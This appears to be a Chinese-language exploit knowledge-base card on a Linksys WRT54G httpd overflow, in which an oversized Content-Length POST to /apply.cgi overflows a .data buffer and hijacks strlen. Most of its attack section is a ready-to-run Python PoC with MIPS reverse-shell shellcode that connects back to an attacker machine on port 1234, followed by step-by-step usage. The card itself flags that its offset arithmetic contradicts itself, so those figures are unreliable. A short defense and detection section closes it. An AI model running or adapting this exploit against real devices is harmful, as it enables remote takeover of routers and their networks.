---
id: binary-pwn-httpd-data-segment-overflow-extern-strlen-hijack-ret2shellcode
title: WRT54G httpd 按 Content-Length 读入 .data 全局缓冲区：溢出覆盖连续可写段劫持 .extern strlen，MIPS ret2shellcode 反弹 shell
type: scenario
domain: binary
path: binary/pwn
technique: data-segment-global-overflow-extern-pointer-hijack-ret2shellcode
tags:
- pwn
- mips
- mipsel
- router
- iot
- firmware
- buffer-overflow
- data-segment
- ret2shellcode
- function-pointer
- content-length
cve: []
severity: critical
confidence: low
affected_versions: WRT54G v3.1，固件 4.00.7 (US)（来自复现环境中的固件镜像名 WRT54Gv3.1_4.00.7_US_code.bin，其余版本未验证）
status: verified
created: '2026-11-17'
updated: '2026-11-17'
verification:
  verified_by: verifier-V888
  verified_at: '2026-11-17T03:53:35+08:00'
  notes: 已对照原文11张图片核对：img/04、img/01 终端路径可见固件镜像名 WRT54Gv3.1_4.00.7_US_code.bin，affected_versions 保留并表述为“来自复现环境镜像名、其余版本未验证”；img/05-07 确认 post_buf=0x10001AD8、size 0x2710、wfread(post_buf,1,content-length) 无校验；img/10 确认 .extern strlen 在 0x1000D7A0；img/11 布局 NOP+shellcode+0x4000 个 0x10001AD8。发现并已在卡内注明：原文 0x1000D7A0-0x10001AD8 实际差值 0xBCC8 而非 0x2F32，且 0x4000 填充终点 0x100081E8 覆盖不到 0x1000D7A0；两处数据自相矛盾，confidence 由 medium 降为 low。原文无反弹 shell 成功截图，PoC 为公开利用改写，需实机验证。
url: /docs/binary/pwn/binary-pwn-httpd-data-segment-overflow-extern-strlen-hijack-ret2shellcode/
draft: false
kb_aliases:
- WRT54G httpd 溢出
- do_apply_post Content-Length 溢出
- post_buf 全局变量溢出
- .extern strlen 覆盖
- MIPS ret2shellcode 反弹 shell
- apply.cgi 溢出
---

## 一句话结论

Linksys WRT54G 路由器 httpd 的 `do_apply_post` 按 HTTP `Content-Length` 把 POST 体读入 `.data` 段全局缓冲区 `post_buf`（0x2710 字节），长度完全不校验；超长 POST 可连续溢出 `.data` 之后的多个连续可写段，覆盖 `strlen` 相关函数指针（原文按 `post_buf+0x2F32` 计算），随后 `strlen(post_buf)` 调用被劫持，PC 跳到用 NOP 雪橇+shellcode 布置好的 `post_buf` 执行，实现 MIPS 反弹 shell（ret2shellcode）。

## 原理

- 漏洞函数（MIPS 反汇编还原）：
  ```
  wreadlen = wfread(post_buf, 1, content-length, fhandle);
  if (wreadlen) strlen(post_buf);
  ```
  `content-length` 直接取自 POST 头内部记录的长度，`do_apply_post` 调用链上没有与 `post_buf` 容量（0x2710）比较；`wfread` 把任意长度的请求体写入全局缓冲区，造成 .data 段溢出。
- `post_buf` 位于 `.data` 段 0x10001AD8，大小 0x2710。IDA 段视图显示 `.data` 之后依次是 `.rld_map`、`.eh_frame`、`.ctors`、`.dtors`、`.jcr`、`.got`、`.sbss`、`.bss`、`.abs`、`.extern`，地址连续且可写（关键条件），溢出可以一路覆盖到 `.extern` 段。
- 偏移数据原文与截图存在出入：IDA 中 `.extern` 的 `strlen` 位于 0x1000D7A0（img/10），与 `post_buf` 0x10001AD8 的实际差值是 0xBCC8（48328），而原文写成 `0x1000D7A0 - 0x10001AD8 = 0x2F32`（12082）；按 PoC 的 `0x2710 + 0x4000` 布局，0x2F32 落在覆盖区内（对应 0x10004A0A），而 0x1000D7A0 已超出填充终点 0x100081E8，说明实际被改写的可能是 strlen 的 GOT/跳转槽而非截图中 .extern 的符号地址。该偏移需在目标固件上调试确认，卡内按“原文所述 0x2F32”保留 exploit 布局。
- 利用布局（提高稳定性）：用 0x00（MIPS 的 `nop`，`sll $0,$0,0`）填满 `post_buf` 前缀作为 NOP 雪橇，末尾放 MIPS 反弹 shell shellcode；`post_buf` 之后 0x4000 字节全部填充 `post_buf` 首地址 0x10001AD8，这样 strlen 指针槽无论落在该区间何处都指向 `post_buf`，PC 跳到缓冲区头部执行 NOP 雪橇后落入 shellcode，避免精确偏移在不同环境下失败。
- Shellcode 为纯 MIPS 系统调用链：`socket(AF_INET, SOCK_STREAM)` → `connect(ip,port)` → `dup2` 三次 → `execve("/bin/sh")`，连接攻击机 1234 端口得到 shell。
- 触发入口为 httpd 的 `/apply.cgi` POST；固件可先用 QEMU（system mode malta 或 chroot + qemu-mipsel-static）仿真，配合 nvram-faker 补 `/dev/nvram` 依赖后启动 httpd。

## 触发条件

- 目标运行存在该 `do_apply_post` 逻辑的 WRT54G 固件（案例镜像 WRT54Gv3.1_4.00.7_US），httpd 对外提供 `/apply.cgi`。
- POST 体长度由 Content-Length 控制且未与 `post_buf` 容量比较，`.data` 后续段连续可写、`.extern` 函数指针未被只读保护（无 RELRO 等缓解）。
- 攻击者能向设备 httpd 发送 HTTP 请求（网络可达），且知道缓冲区与 strlen 指针偏移（同固件固定）。

## 利用步骤

1. 提取固件（binwalk），QEMU 仿真运行 httpd；确认 `/apply.cgi` 可访问、POST 处理逻辑可达。
2. IDA 静态分析 `do_apply_post`：确认 `wfread(post_buf,1,content-length,...)` 无长度校验，记录 `post_buf` 地址（0x10001AD8）与 `.extern` 中 `strlen` 指针地址（0x1000D7A0），算偏移 0x2F32。
3. 查看段表确认 `.data` 到 `.extern` 之间的段连续且可写。
4. 构造 payload：`0x00*(10000-len(shellcode)) + shellcode + p32(0x10001AD8)*(0x4000/4)`，其中 shellcode 为 MIPS 反弹 shell（host/port 写入）。
5. POST 到 `http://<router>/apply.cgi`，长度超过 0x2F32；`wfread` 完成后 `strlen` 被劫持，设备回连攻击机端口，得到 `/bin/sh`。

## PoC

```python
import sys, struct, socket, urllib2

def makepayload(host, port):
    hosts = struct.unpack('<cccc', struct.pack('<L', host))
    ports = struct.unpack('<cccc', struct.pack('<L', port))
    sh  = "\xfa\xff\x0f\x24"   # li t7,-6
    sh += "\x27\x78\xe0\x01"   # nor t7,t7,zero
    sh += "\xfd\xff\xe4\x21"   # addi a0,t7,-3
    sh += "\xfd\xff\xe5\x21"   # addi a1,t7,-3
    sh += "\xff\xff\x06\x28"   # slti a2,zero,-1
    sh += "\x57\x10\x02\x24"   # li v0,4183   # sys_socket
    sh += "\x0c\x01\x01\x01"   # syscall
    sh += "\xff\xff\xa2\xaf"   # sw v0,-1(sp)
    sh += "\xff\xff\xa4\x8f"   # lw a0,-1(sp)
    sh += "\xfd\xff\x0f\x34"   # li t7,0xfffd
    sh += "\x27\x78\xe0\x01"   # nor t7,t7,zero
    sh += "\xe2\xff\xaf\xaf"   # sw t7,-30(sp)  # 0.0.0.0
    sh += struct.pack('<2c', ports[1], ports[0]) + "\x0e\x3c"   # 端口高位
    sh += struct.pack('<2c', ports[1], ports[0]) + "\xce\x35"   # 端口低位
    sh += "\xe4\xff\xae\xaf"   # sw t6,-28(sp)
    sh += struct.pack('<2c', hosts[1], hosts[0]) + "\x0e\x3c"
    sh += struct.pack('<2c', hosts[3], hosts[2]) + "\xce\x35"
    sh += "\xe6\xff\xae\xaf"   # sw t6,-26(sp)
    sh += "\xe2\xff\xa5\x27"   # addiu a1,sp,-30
    sh += "\xef\xff\x0c\x24"   # li t4,-17
    sh += "\x27\x30\x80\x01"   # nor a2,t4,zero
    sh += "\x4a\x10\x02\x24"   # li v0,4170   # sys_connect
    sh += "\x0c\x01\x01\x01"   # syscall
    sh += "\xfd\xff\x11\x24"   # li s1,-3
    sh += "\x27\x88\x20\x02"   # nor s1,s1,zero
    sh += "\xff\xff\xa4\x8f"   # lw a0,-1(sp)
    sh += "\x21\x28\x20\x02"   # move a1,s1
    sh += "\xdf\x0f\x02\x24"   # li v0,4063   # sys_dup2
    sh += "\x0c\x01\x01\x01"   # syscall
    sh += "\xff\xff\x10\x24"   # li s0,-1
    sh += "\xff\xff\x31\x22"   # addi s1,s1,-1
    sh += "\xfa\xff\x30\x16"   # bne s1,s0,dup2_loop
    sh += "\xff\xff\x06\x28"   # slti a2,zero,-1
    sh += "\x62\x69\x0f\x3c\x2f\x2f\xef\x35"  # lui/ori "//bi"
    sh += "\xec\xff\xaf\xaf"
    sh += "\x73\x68\x0e\x3c\x6e\x2f\xce\x35"  # lui/ori "sh/n"
    sh += "\xf0\xff\xae\xaf"
    sh += "\xf4\xff\xa0\xaf"
    sh += "\xec\xff\xa4\x27"
    sh += "\xf8\xff\xa4\xaf"
    sh += "\xfc\xff\xa0\xaf"
    sh += "\xf8\xff\xa5\x27"
    sh += "\xab\x0f\x02\x24"   # li v0,4011   # sys_execve
    sh += "\x0c\x01\x01\x01"   # syscall
    return sh

target = sys.argv[1]
sip, sport = '192.168.1.100', 1234          # 攻击机反弹地址
host = socket.ntohl(struct.unpack('<I', socket.inet_aton(sip))[0])
payload = makepayload(host, sport)
addr = struct.pack("<L", 0x10001AD8)        # post_buf 首地址
buf = "\x00"*(10000-len(payload)) + payload + addr*(0x4000/4)
req = urllib2.Request("http://%s/apply.cgi" % target, buf)
print urllib2.urlopen(req).read()
```

```text
布局：post_buf[0x2710] = 0x00 雪橇 + shellcode
      其后 0x4000 字节 = p32(0x10001AD8) 重复
偏移：strlen 指针 0x1000D7A0 - post_buf 0x10001AD8 = 0x2F32
结果：wfread 返回后调用 strlen 被劫持 → 跳到 post_buf 执行 → 回连 192.168.1.100:1234
```

> 原文未贴出反弹 shell 成功截图；PoC 为公开利用改写，需在同版本固件仿真/实机上验证。

## 变体与关联

- 变体：同类“Content-Length 决定读入长度、写入全局缓冲区无校验”的 httpd/cgi 漏洞，可套用“段视图找连续可写段 → 定位 .extern/GOT 函数指针 → 覆盖为缓冲区地址”的通用流程。
- 变体：若 `.data` 之后段不可写或指针有保护，可改用栈溢出/ROP（见关联卡）。
- 关联：[[binary-pwn-libevent-evbuffer-global-overflow-fake-chain-orw]]——全局缓冲区溢出的另一类利用（伪造链）。
- 关联：[[binary-pwn-fini-array-hijack-bss-shellcode]]——BSS 写入 shellcode 并劫持函数指针的通用技巧。
- 关联：[[binary-pwn-stack-dir505-my-cgi-content-length-overflow-mipseb-rop]]——路由器 CGI 的 Content-Length 溢出（栈上，走 ROP）。
- 关联：[[code-analysis-reverse-firmware-qemu-system-mipsel-router-httpd]]——MIPS 路由器固件 QEMU 仿真与 httpd 启动（复现环境）。
- 边界：`.extern` 指针被 RELRO/只读保护、Content-Length 受限、目标架构/固件版本偏移不同则需重新计算。

## 检测与防御

- httpd 对 POST 长度做上限校验（与缓冲区容量比较），使用有界读取/动态分配；全局缓冲区读写保持边界检查。
- 编译时启用 RELRO/PIE/栈保护等缓解，函数指针表只读；对 CGI 做输入长度限制与网关层限速。
- 检测：发往 `/apply.cgi` 等端点的超长 POST（Content-Length 接近/超过 0x2710+0x2F32）；设备异常回连/崩溃；固件流量中出现 0x1000xxxx 地址重复填充特征。
